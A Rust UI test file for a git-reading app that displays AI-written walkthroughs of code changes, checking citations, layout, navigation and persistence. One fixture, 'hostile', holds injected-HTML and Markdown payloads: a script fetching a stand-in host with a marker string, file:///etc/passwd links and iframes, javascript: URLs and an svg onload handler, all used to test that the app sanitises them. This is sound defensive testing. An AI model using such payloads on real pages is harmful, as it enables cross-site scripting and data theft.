use super::{
    reader::{kept, lines, local, same},
    *,
};
use crate::{
    diff_select,
    reader::{Action as Read, At, Format, LIMITS, Means, Mode, Origin, Rehearsal, Request, Scope, Sending, Side, Stage, Step, To, View, atlas::{Atlas, Edit, FEATURE, Remote}},
};
use gpui::{Pixels, Point};
use std::sync::{
    Arc,
    atomic::{AtomicBool, Ordering},
};

const LEFT_OUT: &str = "Estuary pilots never read this";

#[derive(Debug, PartialEq)]
struct There {
    at: Option<At>,
    file: Option<String>,
    view: Option<View>,
}

struct Cited {
    there: There,
    line: u32,
    old: bool,
}

fn heights(edits: &[(u32, &str)]) -> String {
    (1..=300).map(|row| format!("height {row}: {}\n", edits.iter().find(|(at, _)| *at == row).map_or("as surveyed", |(_, said)| said))).collect()
}

fn heights_told(request: &Request) -> String {
    let side = |wanted: Side| request.manifest.sources().iter().find(|source| source.origin.side() == Some(wanted)).map_or_else(String::new, |source| source.id.clone());
    format!("<h1>Two heights changed</h1><p>The spring is new.<cite source=\"{}#L250\"></cite></p><p>The cairn was lower.<cite source=\"{}#L120\"></cite></p>", side(Side::New), side(Side::Old))
}

fn named(request: &Request, path: &str) -> String {
    let held = request.manifest.sources().iter().find(|source| source.origin.path() == Some(Path::new(path)) && matches!(&source.origin, Origin::File { .. }));
    held.map_or_else(String::new, |source| source.id.clone())
}

fn short(request: &Request) -> String {
    format!("<h1>A shorter story</h1><p>One claim.<cite source=\"{}#L4\"></cite></p>", named(request, "src/contours.rs"))
}

fn side_by_side(request: &Request) -> String {
    let id = named(request, "src/contours.rs");
    let lane = |name: &str, last: &str| format!("<div>{}<p>{last}</p></div>", (1..=9).map(|nth| format!("<p>{name} paragraph {nth} says a little about the contours, and then it says a little more.</p>")).collect::<String>());
    let claim = format!("The right column ends with a claim.<cite source=\"{id}#L4\"></cite>");
    let heads: String = (1..=8).map(|nth| format!("<th>Heading number {nth}</th>")).collect();
    let cells: String = (1..=7).map(|nth| format!("<td>The words of cell {nth}</td>")).collect();
    format!(
        "<h1>Side by side</h1><h2>Columns</h2><div class=\"columns\">{}{}</div><h2>Cells</h2><table><tr>{heads}</tr><tr>{cells}<td>The last cell has a source.<cite source=\"{id}#L3\"></cite></td></tr></table><p>The end.</p>",
        lane("Left", "The left column ends."), lane("Right", &claim)
    )
}

fn hostile(request: &Request) -> String {
    let id = named(request, "src/coast.rs");
    match request.identity.format() {
        Format::Html => format!(
            concat!(
                "<h1 onclick=\"fastkraken://push\">Watch the coast</h1><script>fetch('https://x.invalid/{0}')</script><style>@import 'https://x.invalid';</style>",
                "<p>One claim holds.<cite source=\"{1}#L1\"></cite> Another is made up.<cite source=\"src/coast.rs#L1\"></cite></p>",
                "<iframe src=\"file:///etc/passwd\">{0}</iframe><img src=\"https://x.invalid/track.png\"><form action=\"https://x.invalid\"><button>{0}</button></form>",
                "<p>Press <a href=\"https://x.invalid\">the web</a>, <a href=\"file:///etc/passwd\">a file</a>, <a href=\"javascript:alert(1)\">a script</a> or <a href=\"../../secret\">a path</a>.</p>",
                "<svg onload=\"alert(1)\"><text>{0}</text></svg>"
            ),
            LEFT_OUT, id
        ),
        Format::Markdown => format!(
            concat!(
                "# Watch the coast\n\n[One claim holds](source:{}#L1). [Another is made up](source:src/coast.rs#L1).\n\n<script>fetch('https://x.invalid')</script>\n\n",
                "![track](https://x.invalid/track.png)\n\nPress [the web](https://x.invalid), [a file](file:///etc/passwd), [a script](javascript:alert(1)) or [a path](../../secret).\n\n<https://x.invalid>\n"
            ),
            id
        ),
    }
}

impl Replay<'_> {
    fn there(&mut self) -> Result<There> {
        Ok(There {
            at: self.tab.read_with(self.cx, |tab, _| tab.ui.reader.at().cloned())?,
            file: self.chosen_file()?,
            view: self.view_read()?,
        })
    }

    fn line_in_view(&mut self, line: u32, old: bool) -> Result<bool> {
        Ok(self.tab.read_with(self.cx, |tab, _| {
            let Some(doc) = crate::reader::lines(&tab.ui) else { return false };
            let row = doc.lines.iter().position(|held| if old { held.old } else { held.new } == Some(line));
            row.is_some_and(|row| crate::reader::in_view(&tab.ui, row, 0))
        })?)
    }

    fn link_in(&mut self, unit: usize, label: &str) -> Result<To> {
        let found = self.tab.read_with(self.cx, |tab, _| {
            let words = &crate::reader::prose(&tab.ui)?.units.get(unit)?.words;
            words.links.iter().find(|link| words.text[link.range.clone()].contains(label)).map(|link| link.to.clone())
        })?;
        found.ok_or_else(|| format!("Text {unit} has no link that says {label:?}").into())
    }

    fn telling(&mut self) -> Result<bool> {
        Ok(self.tab.read_with(self.cx, |tab, _| tab.ui.reader.telling())?)
    }

    fn height_of(&mut self, text: &str) -> Result<f32> {
        let unit = self.unit(text)?;
        Ok(f32::from(self.point(unit, 0)?.y))
    }

    async fn written_as(&mut self, format: Format, what: &str) -> Result<()> {
        self.ask(Step::Open)?;
        self.previewed(what).await?;
        self.ask(Step::Write(format))?;
        self.previewed(what).await?;
        self.ask(Step::Generate)?;
        self.until(what, |tab| tab.ui.reader.telling() && !tab.ui.reader.proposing()).await?;
        self.landed(what).await
    }

    async fn in_sight(&mut self, text: &str) -> Result<usize> {
        let unit = self.unit(text)?;
        self.tab.update(self.cx, |tab, _, _| crate::reader::reveal(&mut tab.ui, unit, 0..4))?;
        self.landed(text).await?;
        Ok(unit)
    }

    async fn look_up(&mut self, atlas: &Atlas, claim: &str, label: &str, Cited { there, line, old }: Cited) -> Result<()> {
        let unit = self.in_sight(claim).await?;
        let before = self.height_of(claim)?;
        let cite = self.link_in(unit, "[")?;
        let count = self.written_there()?.len();
        self.read_action(Read::Follow(cite.clone()))?;
        self.landed("an opened citation").await?;
        same(&format!("What opening the citation of {claim:?} leaves"), &(self.telling()?, self.height_of(claim)?), &(true, before))?;
        let told = self.written_there()?;
        if told.len() <= count {
            return Err(format!("The citation of {claim:?} shows no excerpt").into());
        }
        let path = there.file.as_deref().ok_or("A citation here belongs to a file")?;
        let text = atlas.git(&["show", &format!("{}:{path}", if old { &atlas.lines } else { &atlas.guide })])?;
        let cited = text.lines().nth(line as usize - 1).ok_or("The cited line is not there")?;
        if !told.iter().any(|said| said.lines().any(|held| held == cited)) {
            return Err(format!("The excerpt under {claim:?} lacks {cited:?}: {told:?}").into());
        }
        let offered = self.unit(label)?;
        let source = self.link_in(offered, label)?;
        self.read_action(Read::Follow(source))?;
        self.landed("what a citation leads to").await?;
        same(&format!("Where the citation of {claim:?} leads"), &self.there()?, &there)?;
        let cited = self.tab.read_with(self.cx, |tab, _| tab.ui.reader.cited())?;
        same(&format!("The lines marked for {claim:?}"), &cited.map(|(side, lines)| (side, *lines.start())), &Some((if old { Side::Old } else { Side::New }, line)))?;
        if there.view != Some(View::Preview) {
            same(&format!("The line cited by {claim:?} in view"), &self.line_in_view(line, old)?, &true)?;
        }
        let back = self.tab.read_with(self.cx, |tab, _| (tab.ui.reader.back_to(), tab.ui.reader.steps_back()))?;
        same("The way back to the walkthrough", &back, &(Some("Back to paragraph"), 1))?;
        self.key("escape")?;
        self.landed("the walkthrough after Escape").await?;
        same(&format!("The paragraph {claim:?} after Escape"), &(self.telling()?, self.height_of(claim)?), &(true, before))?;
        same("The lines marked after Escape", &self.tab.read_with(self.cx, |tab, _| tab.ui.reader.cited())?, &None)?;
        self.read_action(Read::Follow(cite))?;
        self.landed("a closed citation").await?;
        same(&format!("The walkthrough after closing the citation of {claim:?}"), &(self.written_there()?.len(), self.height_of(claim)?), &(count, before))
    }

    pub(super) async fn cites_lead_somewhere(&mut self, atlas: &Atlas) -> Result<()> {
        let file = |view, line, old| Cited { there: There { at: Some(At::Together), file: Some("src/contours.rs".to_owned()), view: Some(view) }, line, old };
        self.look_up(atlas, "The count is the whole trick", "Read the file", file(View::File, 16, false)).await?;
        self.look_up(atlas, "before these changes", "Read the diff", file(View::Diff, 9, true)).await
    }

    pub(super) async fn read_walkthroughs(&mut self, dir: &Path) -> Result<()> {
        let atlas = self.atlas(dir, "told", Remote::Plain).await?;
        let before = kept(&atlas)?;
        let (mark, pages) = (crate::activity::newest(), crate::handoff::opened().len());
        let chosen = self.cx.update(|cx| settings::settings(cx).walkthrough);
        let courier = Arc::new(Rehearsal::new(Some(Rehearsal::pretend(Means::Plan))));
        courier.answer(crate::reader::atlas_article);
        self.choose(&local(FEATURE), "branch.read")?;
        self.landed("the atlas to tell about").await?;
        self.rehearse(&courier, LIMITS)?;

        self.written_as(Format::Html, "the designed walkthrough").await?;
        self.sections_in_turn().await?;
        let file = |path: &str, view, line, old| Cited { there: There { at: Some(At::Together), file: Some(path.to_owned()), view: Some(view) }, line, old };
        self.look_up(&atlas, "The count is the whole trick", "Read the file", file("src/contours.rs", View::File, 16, false)).await?;
        self.look_up(&atlas, "never at its height", "Read the diff", file("src/contours.rs", View::Diff, 3, false)).await?;
        self.look_up(&atlas, "before these changes", "Read the diff", file("src/contours.rs", View::Diff, 9, true)).await?;
        self.look_up(&atlas, "Line 5 does", "Read the file", file("src/contours.rs", View::File, 17, false)).await?;
        self.look_up(&atlas, "must come back with exactly two labels", "Read the file", file("tests/contours.rs", View::File, 9, false)).await?;
        self.look_up(&atlas, "probably has no contours", "Read the file", file("src/contours.rs", View::File, 12, false)).await?;
        self.look_up(&atlas, "read the guide itself", "Open the document", file("docs/guide.md", View::Preview, 1, false)).await?;
        self.beside_the_commits(&atlas).await?;
        self.columns_make_way().await?;
        self.read_it_comfortably().await?;
        self.sources_by_keyboard(&atlas).await?;
        self.told_again_behind_the_exact_text(&courier).await?;
        self.claims_at_the_side(&courier).await?;
        self.a_whole_answer_is_kept(&courier).await?;
        courier.answer(crate::reader::atlas_article);

        self.written_as(Format::Markdown, "the plain walkthrough").await?;
        self.sections_in_turn().await?;
        self.look_up(&atlas, "When the number of a line divides by five", "Read the file", file("src/contours.rs", View::File, 16, false)).await?;
        self.look_up(&atlas, "The rule looks at", "Read the diff", file("src/contours.rs", View::Diff, 3, false)).await?;
        self.look_up(&atlas, "read the guide itself", "Open the document", file("docs/guide.md", View::Preview, 1, false)).await?;
        self.nothing_sent_since(mark, pages)?;
        same("The repository after two walkthroughs", &kept(&atlas)?, &before)?;

        self.lines_far_down(&atlas, &courier).await?;
        self.read_nothing_hostile(&atlas, &courier).await?;
        self.the_walkthrough_is_kept(&atlas).await?;
        self.cx.update(|cx| settings::Settings::update(cx, |held| held.walkthrough = chosen));
        Ok(())
    }

    async fn a_whole_answer_is_kept(&mut self, courier: &Arc<Rehearsal>) -> Result<()> {
        for account in [None, Some(Rehearsal::pretend(Means::Key))] {
            let released = Arc::new(AtomicBool::new(false));
            let waits = released.clone();
            courier.answer(move |request| {
                let until = Instant::now() + Duration::from_secs(10);
                while !waits.load(Ordering::Acquire) && Instant::now() < until {
                    std::thread::sleep(Duration::from_millis(5));
                }
                short(request)
            });
            self.ask(Step::Open)?;
            self.previewed("the preview before the connection changes").await?;
            let count = courier.sent().len();
            self.ask(Step::Generate)?;
            self.until("the whole answer being checked", |tab| tab.ui.reader.preview().and_then(|preview| preview.stage()) == Some(Stage::Checking)).await?;
            courier.switch(account);
            self.tab.update(self.cx, |tab, _, cx| crate::reader::account_changed(tab, cx))?;
            same("A whole answer once its connection changed", &self.tab.read_with(self.cx, |tab, _| tab.ui.reader.sending())?, &Some(Sending::Going))?;
            released.store(true, Ordering::Release);
            self.until("the walkthrough that was paid for", |tab| tab.ui.reader.telling() && !tab.ui.reader.proposing()).await?;
            self.landed("the walkthrough that was paid for").await?;
            self.says("A shorter story")?;
            same("The requests for one walkthrough", &courier.sent().len(), &(count + 1))?;
            courier.switch(Some(Rehearsal::pretend(Means::Plan)));
            self.tab.update(self.cx, |tab, _, cx| crate::reader::account_changed(tab, cx))?;
        }
        Ok(())
    }

    async fn sections_in_turn(&mut self) -> Result<()> {
        self.key("home")?;
        self.landed("the top of the walkthrough").await?;
        self.says("Every fifth line now says how high it is")?;
        let at = |replay: &mut Self| replay.tab.read_with(replay.cx, |tab, _| tab.ui.reader.section());
        same("The section at the top", &at(self)?, &None)?;
        for (section, title) in ["Which contours get a label?", "What is tested, and what is only likely", "The map explains itself"].into_iter().enumerate() {
            self.key("alt-right")?;
            self.landed(title).await?;
            let unit = self.unit(title)?;
            let seen = self.tab.read_with(self.cx, |tab, _| crate::reader::in_view(&tab.ui, unit, 0))?;
            same(title, &(at(self)?, seen), &(Some(section), true))?;
        }
        self.key("alt-left")?;
        self.landed("the section before").await?;
        same("The section before the last", &at(self)?, &Some(1))
    }

    async fn beside_the_commits(&mut self, atlas: &Atlas) -> Result<()> {
        let claim = "must come back with exactly two labels";
        self.in_sight(claim).await?;
        let before = self.height_of(claim)?;
        self.read_action(Read::Tell(false))?;
        self.landed("the original commits").await?;
        same("What is read beside the walkthrough", &(self.telling()?, self.chapter()?.0), &(false, atlas.metres.clone()))?;
        self.chapter_as_git_has_it(atlas, &atlas.metres).await?;
        self.key("alt-right")?;
        self.landed("the second original chapter").await?;
        self.chapter_as_git_has_it(atlas, &atlas.labels).await?;
        self.key("end")?;
        self.landed("the end of the original chapter").await?;
        let place = self.top()?;
        self.read_action(Read::Tell(true))?;
        self.landed("the walkthrough again").await?;
        same("The paragraph after the original commits", &(self.telling()?, self.height_of(claim)?), &(true, before))?;
        self.read_action(Read::Tell(false))?;
        self.landed("the original commits again").await?;
        same("The original chapter after the walkthrough", &(self.chapter()?.0, self.top()?), &(atlas.labels.clone(), place))?;
        self.read_action(Read::Tell(true))?;
        self.files("the files beside the walkthrough").await?;
        same("The scope after switching", &self.tab.read_with(self.cx, |tab, _| tab.ui.reader.at().cloned())?, &Some(At::Together))?;
        self.read_action(Read::Read(Mode::Chapters))?;
        self.landed("the walkthrough after the files").await?;
        same("The paragraph after the files", &(self.telling()?, self.height_of(claim)?), &(true, before))
    }

    fn lanes(&mut self) -> Result<[Point<Pixels>; 2]> {
        let found = ["A peak of 230 m must come back", "No test looks at a tile below sea level"].map(|text| {
            let unit = self.unit(text)?;
            self.point(unit, 0)
        });
        let [one, two] = found;
        Ok([one?, two?])
    }

    async fn resized(&mut self, width: f32, height: f32, what: &str) -> Result<()> {
        self.cx.update_window(self.tab.into(), |_, window, _| window.resize(gpui::size(gpui::px(width), gpui::px(height))))?;
        let start = Instant::now();
        while self.cx.update_window(self.tab.into(), |_, window, _| f32::from(window.viewport_size().width))? != width {
            if start.elapsed() > Duration::from_secs(10) {
                return Err(format!("The window never became {width} wide for {what}").into());
            }
            self.cx.background_executor().timer(Duration::from_millis(12)).await;
        }
        self.landed(what).await
    }

    async fn columns_make_way(&mut self) -> Result<()> {
        self.in_sight("A peak of 230 m must come back").await?;
        let [one, two] = self.lanes()?;
        same("Two columns in a wide window", &(one.y == two.y, one.x < two.x), &(true, true))?;
        let order = self.written_there()?;
        self.resized(520., 900., "the walkthrough in a narrow window").await?;
        self.in_sight("A peak of 230 m must come back").await?;
        let [one, two] = self.lanes()?;
        same("Two columns in a narrow window", &(one.x == two.x, one.y < two.y), &(true, true))?;
        let idea = self.in_sight("never at its height").await?;
        let (above, cutout) = (self.height_of("The count is the whole trick")?, f32::from(self.point(idea, 0)?.y));
        same("A cutout below its paragraph", &(above < cutout), &true)?;
        same("The order of the text in a narrow window", &self.written_there()?, &order)?;
        self.resized(760., 760., "the walkthrough in a window of middling width").await?;
        self.in_sight("A peak of 230 m must come back").await?;
        let [one, two] = self.lanes()?;
        same("Two columns in a window of middling width", &(one.y == two.y, one.x < two.x), &(true, true))?;
        self.read_action(Read::Size(8))?;
        self.in_sight("A peak of 230 m must come back").await?;
        let [one, two] = self.lanes()?;
        same("Two columns in large type", &(one.x == two.x, one.y < two.y), &(true, true))?;
        self.read_action(Read::Size(-8))?;
        self.resized(1180., 760., "the walkthrough in a wide window").await
    }

    async fn read_it_comfortably(&mut self) -> Result<()> {
        let claim = "must come back with exactly two labels";
        let unit = self.in_sight(claim).await?;
        self.key("f")?;
        self.until("Focus in the walkthrough", |tab| tab.ui.reader.quiet()).await?;
        self.landed("the walkthrough in Focus").await?;
        let seen = self.tab.read_with(self.cx, |tab, _| crate::reader::in_view(&tab.ui, unit, 0))?;
        same("The paragraph in Focus", &(self.telling()?, seen), &(true, true))?;
        self.key("escape")?;
        self.until("Focus left", |tab| !tab.ui.reader.quiet() && tab.ui.reader.open()).await?;
        self.look_for("off-by-one").await?;
        let found = self.unit("off-by-one")?;
        same("Words found in a column", &self.found()?, &(Some("1 of 1".to_owned()), Some(found), true))?;
        self.key("escape")?;
        self.until("the find bar closed", |tab| crate::find::shown(&tab.ui).is_none() && tab.ui.reader.open()).await?;
        let idea = self.in_sight("never at its height").await?;
        let (start, end) = (self.point(idea, 0)?, self.point(idea, 8)?);
        self.press_prose(start, 1)?;
        self.drag(end)?;
        self.action(Action::Text(diff_select::Action::Release))?;
        same("Words chosen in a cutout", &self.copied_by("words of a cutout", "cmd-c").await?, &"The rule".to_owned())?;
        self.key("escape")?;
        self.until("the selection cleared", |tab| diff_select::current(&tab.ui).is_none() && tab.ui.reader.open()).await
    }

    async fn sources_by_keyboard(&mut self, atlas: &Atlas) -> Result<()> {
        self.key("home")?;
        self.landed("the top before the keys").await?;
        let before = self.written_there()?;
        self.key("n")?;
        self.landed("the first source by key").await?;
        self.key("enter")?;
        self.landed("a source opened by key").await?;
        let opened = self.written_there()?;
        same("What Return opens", &(opened.len() > before.len(), opened.iter().any(|text| text.contains("any of them is. Every fifth line now carries its height."))), &(true, true))?;
        self.key("n")?;
        self.landed("the way to the source by key").await?;
        self.key("enter")?;
        self.landed("the source by key").await?;
        same("What Return follows", &(self.telling()?, self.there()?.at), &(false, Some(At::Commit(atlas.labels.clone()))))?;
        self.key("escape")?;
        self.landed("the walkthrough after a source by key").await?;
        self.key("shift-n")?;
        self.landed("the source before by key").await?;
        self.key("enter")?;
        self.landed("a source closed by key").await?;
        same("The walkthrough after its sources by key", &(self.telling()?, self.written_there()?), &(true, before))
    }

    async fn told_again_behind_the_exact_text(&mut self, courier: &Arc<Rehearsal>) -> Result<()> {
        let articles: [(fn(&Request) -> String, &str); 2] = [(short, "A shorter story"), (crate::reader::atlas_article, "read the guide itself")];
        for (article, said) in articles {
            courier.answer(article);
            self.ask(Step::Open)?;
            self.previewed("the preview of another telling").await?;
            courier.hold(true);
            self.ask(Step::Generate)?;
            self.ask(Step::Exact(true))?;
            self.until("the exact text while an answer is written", |tab| tab.ui.reader.preview().is_some_and(|preview| preview.exact().is_some() && preview.sending() == Sending::Going)).await?;
            self.cx.update_window(self.tab.into(), |_, window, cx| window.draw(cx).clear(cx))?;
            courier.hold(false);
            self.until("an answer behind the exact text", |tab| tab.ui.reader.telling() && !tab.ui.reader.proposing()).await?;
            self.landed("an answer behind the exact text").await?;
            self.key("end")?;
            self.landed("the end of another telling").await?;
            let unit = self.unit(said)?;
            let seen = self.tab.read_with(self.cx, |tab, _| crate::reader::in_view(&tab.ui, unit, 0))?;
            same(&format!("The end of the telling that says {said:?}"), &seen, &true)?;
        }
        Ok(())
    }

    async fn claims_at_the_side(&mut self, courier: &Arc<Rehearsal>) -> Result<()> {
        courier.answer(side_by_side);
        self.written_as(Format::Html, "the walkthrough with much at its side").await?;
        self.source_and_back("The right column ends with a claim", Some(500.)).await?;
        self.resized(700., 760., "the walkthrough with a wide table").await?;
        self.source_and_back("The last cell has a source", None).await?;
        self.resized(1180., 760., "the walkthrough in a wide window again").await
    }

    async fn source_and_back(&mut self, claim: &str, narrower: Option<f32>) -> Result<()> {
        let unit = self.in_sight(claim).await?;
        let before = self.point(unit, 0)?;
        let cite = self.link_in(unit, "[")?;
        self.read_action(Read::Follow(cite.clone()))?;
        self.landed("a source at the side").await?;
        let unit = self.unit(claim)?;
        same(&format!("Where {claim:?} is once its source is open"), &self.point(unit, 0)?, &before)?;
        let offered = self.unit("Read the file")?;
        let source = self.link_in(offered, "Read the file")?;
        self.read_action(Read::Follow(source))?;
        self.landed("the file of a claim at the side").await?;
        same("What is read for a claim at the side", &self.telling()?, &false)?;
        if let Some(width) = narrower {
            self.resized(width, 760., "a narrower window away from the walkthrough").await?;
        }
        self.key("escape")?;
        self.landed("a claim at the side after Escape").await?;
        let unit = self.unit(claim)?;
        let seen = self.tab.read_with(self.cx, |tab, _| crate::reader::in_view(&tab.ui, unit, 0))?;
        same(&format!("{claim:?} in view after Escape"), &(self.telling()?, seen), &(true, true))?;
        if narrower.is_none() {
            same(&format!("Where {claim:?} is after Escape"), &self.point(unit, 0)?, &before)?;
        }
        self.read_action(Read::Follow(cite))?;
        self.landed("a closed source at the side").await
    }

    async fn lines_far_down(&mut self, atlas: &Atlas, courier: &Arc<Rehearsal>) -> Result<()> {
        let path = "survey/north.txt";
        let first = atlas.commit(84, &[&atlas.guide], &[Edit::write(path, heights(&[(120, "a low cairn")]))], "List the heights")?;
        let second = atlas.commit(85, &[&first], &[Edit::write(path, heights(&[(120, "a cairn"), (250, "a spring")]))], "Correct two heights")?;
        self.read_action(Read::Open(Scope::Commit(second.clone())))?;
        self.landed("the commit that corrects two heights").await?;
        self.rehearse(courier, LIMITS)?;
        courier.answer(heights_told);
        self.written_as(Format::Html, "the walkthrough of two heights").await?;
        for (claim, label, view, side, line) in [("The spring is new", "Read the file", View::File, Side::New, 250), ("The cairn was lower", "Read the diff", View::Diff, Side::Old, 120)] {
            let unit = self.in_sight(claim).await?;
            let before = self.height_of(claim)?;
            let cite = self.link_in(unit, "[")?;
            self.read_action(Read::Follow(cite.clone()))?;
            self.landed("an excerpt of the heights").await?;
            let offered = self.unit(label)?;
            let source = self.link_in(offered, label)?;
            self.read_action(Read::Follow(source))?;
            self.landed("a line far down").await?;
            let there = There { at: Some(At::Commit(second.clone())), file: Some(path.to_owned()), view: Some(view) };
            same(&format!("The line and side of {claim:?}"), &(self.there()?, self.line_in_view(line, side == Side::Old)?), &(there, true))?;
            if view == View::File {
                same("The line a citation leads to", &self.line_read()?, &line)?;
            }
            self.key("escape")?;
            self.landed("the walkthrough of two heights again").await?;
            same(&format!("The paragraph {claim:?} after Escape"), &self.height_of(claim)?, &before)?;
            self.read_action(Read::Follow(cite))?;
            self.landed("a closed excerpt").await?;
        }
        self.read_closed().await
    }

    async fn read_nothing_hostile(&mut self, atlas: &Atlas, courier: &Arc<Rehearsal>) -> Result<()> {
        let coast = atlas.commit(86, &[&atlas.guide], &[Edit::write("src/coast.rs", "pub struct Coast;\n"), Edit::write("docs/asides.md", format!("{LEFT_OUT}\n"))], "Start the coast")?;
        atlas.branch("feature/coast", &coast)?;
        self.tip_listed("feature/coast", &coast).await?;
        self.choose(&local("feature/coast"), "branch.read")?;
        self.landed("the coast").await?;
        self.rehearse(courier, LIMITS)?;
        courier.answer(hostile);
        let before = kept(atlas)?;
        let (mark, pages) = (crate::activity::newest(), crate::handoff::opened().len());
        for format in Format::ALL {
            self.written_as(format, "a hostile walkthrough").await?;
            let told = self.written_there()?;
            same("What a forbidden element leaves", &told.iter().any(|text| text.contains(LEFT_OUT)), &false)?;
            let links = self.tab.read_with(self.cx, |tab, _| {
                let prose = crate::reader::prose(&tab.ui)?;
                Some(prose.units.iter().flat_map(|unit| &unit.words.links).map(|link| link.to.clone()).collect::<Vec<_>>())
            })?;
            same("The links of a hostile walkthrough", &links, &Some(vec![To::Cite(0), To::Cite(1)]))?;
            self.says("Press the web, a file, a script or a path.")?;
            self.says("[unavailable]")?;
            self.read_action(Read::Follow(To::Cite(1)))?;
            self.landed("a made-up citation").await?;
            let said = self.tab.read_with(self.cx, |tab, _| tab.ui.notices.newest().map(|notice| notice.title.clone()))?;
            same("What a made-up citation says", &(said, self.telling()?, self.written_there()?), &(Some("This source is unavailable".to_owned()), true, told))?;
            for written in ["https://x.invalid", "file:///etc/passwd", "../../secret", "source:src/coast.rs#L1", "docs/guide.md"] {
                self.read_action(Read::Follow(written.into()))?;
                self.landed("an address in a walkthrough").await?;
                same(&format!("What following {written} does"), &(self.telling()?, self.tab.read_with(self.cx, |tab, _| tab.ui.reader.steps_back())?), &(true, 0))?;
            }
        }
        self.nothing_sent_since(mark, pages)?;
        same("The repository after hostile walkthroughs", &kept(atlas)?, &before)?;

        let sent = courier.sent().len();
        courier.answer(|_| "I cannot help with that.".to_owned());
        self.ask(Step::Open)?;
        self.previewed("the preview before an answer that is no article").await?;
        self.ask(Step::Write(Format::Html))?;
        self.previewed("the preview before an answer that is no article").await?;
        self.ask(Step::Generate)?;
        self.until("an answer that is no article", |tab| tab.ui.reader.preview().is_some_and(|preview| preview.told().is_some_and(|told| told.contains("not written in HTML")))).await?;
        self.previewed("an answer that is no article").await?;
        same("The requests after an answer that is no article", &courier.sent().len(), &(sent + 1))?;
        self.ask(Step::Leave)?;
        self.landed("the walkthrough from before").await?;
        same("The walkthrough from before", &self.telling()?, &true)?;

        let shoal = atlas.commit(87, &[&coast], &[Edit::write("src/shoal.rs", "pub struct Shoal;\n")], "Start the shoals")?;
        atlas.branch("feature/coast", &shoal)?;
        self.tip_listed("feature/coast", &shoal).await?;
        self.until("the walkthrough of what was", |tab| tab.ui.reader.outdated() && tab.ui.reader.settled()).await?;
        self.landed("the walkthrough of what was").await?;
        same("What the walkthrough covers once the branch moved", &(self.telling()?, self.written_there()?.iter().any(|text| text.contains("Watch the coast"))), &(true, true))?;
        self.read_closed().await
    }

    async fn the_walkthrough_is_kept(&mut self, atlas: &Atlas) -> Result<()> {
        self.launched_again(atlas, FEATURE).await?;
        self.choose(&local(FEATURE), "branch.read")?;
        self.landed("the atlas after a relaunch").await?;
        let held = self.tab.read_with(self.cx, |tab, _| (tab.ui.reader.walkthrough().is_some(), tab.ui.reader.telling(), tab.ui.reader.writing()))?;
        same("The walkthrough after a relaunch", &held, &(true, true, false))?;
        let told = self.written_there()?;
        let has = |text: &str| told.iter().any(|said| said.contains(text));
        same("The newest of three walkthroughs after a relaunch", &(has("When the number of a line divides by five"), has("The count is the whole trick"), has("One claim.")), &(true, false, false))?;
        self.read_action(Read::Tell(false))?;
        self.landed("the original commits after a relaunch").await?;
        let commits = lines(atlas, &["rev-list", &format!("main..{FEATURE}")])?;
        let (oid, _) = self.chapter()?;
        same("An original chapter after a relaunch", &commits.contains(&oid), &true)?;
        self.chapter_as_git_has_it(atlas, &oid).await?;
        self.read_closed().await
    }
}
